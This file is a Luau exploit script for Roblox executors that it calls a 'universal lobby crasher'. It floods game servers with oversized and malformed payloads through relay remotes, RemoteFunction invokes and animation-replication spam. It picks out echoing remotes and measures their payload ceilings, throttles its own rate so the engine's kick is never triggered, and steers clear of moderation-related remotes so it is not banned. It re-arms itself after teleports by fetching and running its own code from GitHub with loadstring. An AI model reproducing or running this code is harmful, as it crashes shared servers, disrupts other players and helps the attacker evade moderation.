-- crash.lua v3 — universal lobby crasher | executor-side Luau, GitHub/loadstring edition
-- vectors: echo-remote relay flood (payload sized to the relay's accepted ceiling), brute sweep,
-- RemoteFunction dispatch load, Animator animation-state replication storm.
-- no chat path. Kill: getgenv().crasher_stop = true

local SELF_URL = "https://raw.githubusercontent.com/Rayant639/rblx-crash/main/crash.lua?v=3"

local CFG = {
    rate             = 260,      -- total fires/s across every worker (engine throttles FireServer ~500 req/s per client)
    burst            = 48,       -- token bucket depth
    ramp_seconds     = 5,        -- start at 40% budget, reach 100% over this
    jitter           = 0.012,    -- max random extra wait after each fire (s)
    threads_echo     = 2,        -- workers per echo-confirmed remote
    sweep_min        = 0.08,     -- brute sweep interval bounds (s)
    sweep_max        = 0.22,
    probe_timeout    = 1.2,      -- echo probe wait per suspect
    ceiling_timeout  = 0.6,      -- echo size-ceiling test wait per step
    max_probe        = 48,
    use_functions    = true,     -- RemoteFunction dispatch threads
    anim_flood       = true,     -- Animator replication storm
    anim_threads     = 2,
    persist_teleport = true,     -- queue_on_teleport re-arm for round-based games
    verbose          = true,
    run_seconds      = math.huge, -- inf = until stopped or the server dies
}

local ST = getgenv().__crshr or {}
getgenv().__crshr = ST
if ST.running then warn("[crash] already running") return end
ST.running, ST.stop = true, false
getgenv().crasher_stop = false

local function stopped() return ST.stop == true or getgenv().crasher_stop == true end
local function log(msg) if CFG.verbose then print("[crash] " .. msg) end end

local fires = 0
local started = os.clock()

-- token bucket shared by every worker: keeps total client->server FireServer rate
-- under the engine's own throttle so the kick never lands on us
local Bucket = {}
Bucket.__index = Bucket

local function new_bucket(rate, burst)
    return setmetatable({ rate = rate, burst = burst, tokens = burst, last = os.clock() }, Bucket)
end

function Bucket:take()
    while true do
        local now = os.clock()
        self.tokens = math.min(self.burst, self.tokens + (now - self.last) * self.rate)
        self.last = now
        if self.tokens >= 1 then
            self.tokens -= 1
            return
        end
        task.wait((1 - self.tokens) / self.rate)
    end
end

-- ── payload lab ────────────────────────────────────────────────────────────
local function rnd(a, b) return math.random(a, b) end

local function chain(depth)
    local root = {}
    local cur = root
    for _ = 1, depth do
        local nxt = {}
        cur[1] = nxt
        cur = nxt
    end
    cur[1] = "CRSH"
    return root
end

local function nanbag(n)
    local nan, inf = 0 / 0, 1 / 0
    local t = {}
    for i = 1, n do
        t[i] = {
            nan, inf, -inf,
            Vector3.new(nan, nan, nan),
            Vector3.new(inf, 0, -inf),
            CFrame.new(nan, nan, nan),
        }
    end
    return t
end

local function dict(n)
    local t = {}
    for i = 1, n do
        t["k" .. i] = i
    end
    return t
end

local function mixed()
    return {
        workspace, game, "CRSH", 1e308, -1e308, 0 / 0, 1 / 0,
        Vector3.new(0 / 0, 0 / 0, 0 / 0),
        CFrame.new(0 / 0, 0 / 0, 0 / 0),
        { 1, 2, 3, workspace },
        string.rep("\0\255", 1024),
    }
end

-- prebuilt at boot with randomised sizes: heavy per call, zero alloc per fire, varies per run
local POOL = {
    string.rep("A", rnd(16000, 56000)),
    string.rep(string.char(0, 1, 2, 255, 254, 253), rnd(2000, 6000)),
    table.create(rnd(5000, 25000), "CRSH"),
    chain(rnd(24, 72)),
    nanbag(rnd(60, 240)),
    dict(rnd(2000, 8000)),
    mixed(),
}
-- UnreliableRemoteEvent caps around 900 bytes per event
local POOL_SMALL = {
    string.rep("A", 512),
    string.rep("A", 900),
    table.create(64, "C"),
}
log(("%d payload tiers prebuilt"):format(#POOL))

-- 1 ── scan every remote on this client
local all = {}
pcall(function()
    for _, d in ipairs(game:GetDescendants()) do
        if d:IsA("RemoteEvent") or d:IsA("UnreliableRemoteEvent") or d:IsA("RemoteFunction") then
            all[#all + 1] = d
        end
    end
end)

-- skip every remote whose path smells like chat / moderation / purchases / saved data / teleports:
-- those are ban, honeypot and wasted-vector surfaces, not crash vectors
local DANGER = {
    "chat", "say", "ban", "kick", "report", "moderat", "admin", "blacklist", "whitelist",
    "purchase", "receipt", "robux", "market", "trade", "save", "data", "log", "audit",
    "vote", "appeal", "teleport",
}
local function dangerous(r)
    local p = string.lower(r:GetFullName())
    for _, w in ipairs(DANGER) do
        if string.find(p, w, 1, true) then return true end
    end
    return false
end

local remotes = {}
for _, r in ipairs(all) do
    if not dangerous(r) then remotes[#remotes + 1] = r end
end
log(("%d remotes scanned → %d usable"):format(#all, #remotes))

-- 2 ── listener-bearing RemoteEvents = server->client push paths
local suspects = {}
if type(getconnections) == "function" then
    for _, r in ipairs(remotes) do
        if r:IsA("RemoteEvent") then
            local ok, conns = pcall(getconnections, r.OnClientEvent)
            if ok and #conns > 0 then suspects[#suspects + 1] = r end
        end
    end
end
log(("%d listener-bearing remotes"):format(#suspects))

-- 3 ── echo probe: fire a marker; if it bounces back through OnClientEvent the server relays
local echo_remotes = {}
for i, r in ipairs(suspects) do
    if i > CFG.max_probe or stopped() then break end
    local marker = ("CRSH_PRB_%d_%d"):format(math.random(1, 1e9), i)
    local got = false
    local conn = r.OnClientEvent:Connect(function(...)
        for k = 1, select("#", ...) do
            local v = select(k, ...)
            if typeof(v) == "string" and string.find(v, marker, 1, true) then
                got = true
                break
            end
        end
    end)
    pcall(function() r:FireServer(marker) end)
    local t0 = os.clock()
    while os.clock() - t0 < CFG.probe_timeout and not got do task.wait(0.05) end
    conn:Disconnect()
    if got then
        echo_remotes[#echo_remotes + 1] = r
        log("echo confirmed: " .. r:GetFullName())
    end
    task.wait(math.random() * 0.15) -- jittered probe cadence
end

-- 4 ── size ceiling per relay: ladder a marker up until it stops coming back
local function accepts(r, size)
    local marker = ("CRSH_SZ%d_%d"):format(size, math.random(1, 1e9))
    local body = marker .. string.rep("B", math.max(0, size - #marker))
    local got = false
    local conn = r.OnClientEvent:Connect(function(...)
        for k = 1, select("#", ...) do
            local v = select(k, ...)
            if typeof(v) == "string" and string.find(v, marker, 1, true) then
                got = true
                break
            end
        end
    end)
    pcall(function() r:FireServer(body) end)
    local t0 = os.clock()
    while os.clock() - t0 < CFG.ceiling_timeout and not got do task.wait(0.05) end
    conn:Disconnect()
    return got
end

local echo_cap = {}
for _, r in ipairs(echo_remotes) do
    if stopped() then break end
    local best = 0
    for _, s in ipairs({ 512, 4096, 16384, 65536 }) do
        if accepts(r, s) then best = s else break end
    end
    echo_cap[r] = best
    log(("echo ceiling %s: %d B"):format(r.Name, best))
end

-- 5 ── workers
local bucket = new_bucket(CFG.rate, CFG.burst)

local function sized_string(n)
    local head = ("CRSH_%x"):format(math.random(1, 0x7fffffff))
    return head .. string.rep("A", math.max(0, n - #head))
end

local function fire(r, payload)
    bucket:take()
    pcall(function() r:FireServer(payload) end)
    fires += 1
    if CFG.jitter > 0 then task.wait(math.random() * CFG.jitter) end
end

local function invoke(r, payload)
    bucket:take()
    pcall(function() r:InvokeServer(payload) end)
    fires += 1
end

-- echo-confirmed relays: dedicated workers, payload fitted to the measured ceiling
for _, r in ipairs(echo_remotes) do
    local n = echo_cap[r]
    if not n or n < 512 then n = 8192 end
    for _ = 1, CFG.threads_echo do
        task.spawn(function()
            while not stopped() do fire(r, sized_string(n)) end
        end)
    end
end

-- brute sweep: every usable remote once per jittered interval
if #remotes > 0 then
    task.spawn(function()
        while not stopped() do
            for _, r in ipairs(remotes) do
                if stopped() then break end
                if r:IsA("RemoteFunction") then
                    -- covered by the dispatch threads below
                elseif r:IsA("UnreliableRemoteEvent") then
                    fire(r, POOL_SMALL[math.random(1, #POOL_SMALL)])
                else
                    fire(r, POOL[math.random(1, #POOL)])
                end
            end
            task.wait(CFG.sweep_min + math.random() * (CFG.sweep_max - CFG.sweep_min))
        end
    end)
end

-- RemoteFunction dispatch threads: every InvokeServer lands in a server handler queue
local fn_threads = 0
if CFG.use_functions then
    local rf = {}
    for _, r in ipairs(remotes) do
        if r:IsA("RemoteFunction") then rf[#rf + 1] = r end
    end
    fn_threads = math.min(#rf, 6)
    for i = 1, fn_threads do
        local r = rf[i]
        task.spawn(function()
            while not stopped() do
                invoke(r, POOL[math.random(1, #POOL)])
                task.wait(math.random() * CFG.jitter)
            end
        end)
    end
    if fn_threads > 0 then log(("function dispatch threads: %d"):format(fn_threads)) end
end

-- 6 ── Animator replication storm: Play/Stop on the replicated Animator relays to every client
local STOCK_ANIMS = {
    "rbxassetid://507766666", "rbxassetid://507766951", "rbxassetid://507766388",
    "rbxassetid://507777826", "rbxassetid://507767714", "rbxassetid://507765000",
    "rbxassetid://507767968", "rbxassetid://507765644", "rbxassetid://507784897",
}

local function start_anim_flood()
    local lp = game:GetService("Players").LocalPlayer
    local char = lp and lp.Character
    if not char then return end
    local hum = char:FindFirstChildOfClass("Humanoid")
    local animator = hum and hum:FindFirstChildOfClass("Animator")
    if not animator then return end
    local ids = {}
    for _, tr in ipairs(hum:GetPlayingAnimationTracks()) do
        local a = tr.Animation
        if a and a.AnimationId ~= "" then ids[#ids + 1] = a.AnimationId end
    end
    for _, id in ipairs(STOCK_ANIMS) do ids[#ids + 1] = id end
    local tracks = {}
    for _, id in ipairs(ids) do
        local a = Instance.new("Animation")
        a.AnimationId = id
        local ok, tr = pcall(function() return animator:LoadAnimation(a) end)
        if ok and tr then tracks[#tracks + 1] = tr end
    end
    if #tracks == 0 then return end
    log(("anim flood: %d tracks armed"):format(#tracks))
    for _ = 1, CFG.anim_threads do
        task.spawn(function()
            while not stopped() do
                local tr = tracks[math.random(1, #tracks)]
                pcall(function() tr:Play(0, 1, math.random(3, 60) / 10) end)
                pcall(function() tr:Stop(0) end)
                task.wait(math.random() * 0.01)
            end
        end)
    end
end

if CFG.anim_flood then pcall(start_anim_flood) end

-- 7 ── budget ramp: start at 40%, reach full budget over ramp_seconds
if CFG.ramp_seconds > 0 then
    task.spawn(function()
        local t0 = os.clock()
        while not stopped() do
            local f = (os.clock() - t0) / CFG.ramp_seconds
            if f >= 1 then break end
            bucket.rate = CFG.rate * (0.4 + 0.6 * f)
            task.wait(0.2)
        end
        bucket.rate = CFG.rate
    end)
end

-- 8 ── re-arm after server teleports (round-based games keep the client alive across places)
if CFG.persist_teleport and type(queue_on_teleport) == "function" then
    pcall(queue_on_teleport, ('loadstring(game:HttpGet("%s"))()'):format(SELF_URL))
    log("teleport persistence queued")
end

log(("live — %d echo | %d brute | %d fn | anim=%s | budget %d/s | kill: getgenv().crasher_stop = true")
    :format(#echo_remotes, #remotes, fn_threads, tostring(CFG.anim_flood), CFG.rate))

if CFG.run_seconds < math.huge then
    task.spawn(function()
        task.wait(CFG.run_seconds)
        ST.stop = true
    end)
end

task.spawn(function()
    while not stopped() do task.wait(0.25) end
    ST.running = false
    local el = math.max(0.01, os.clock() - started)
    log(("stopped — %d fires in %.1fs (%.0f/s)"):format(fires, el, fires / el))
end)
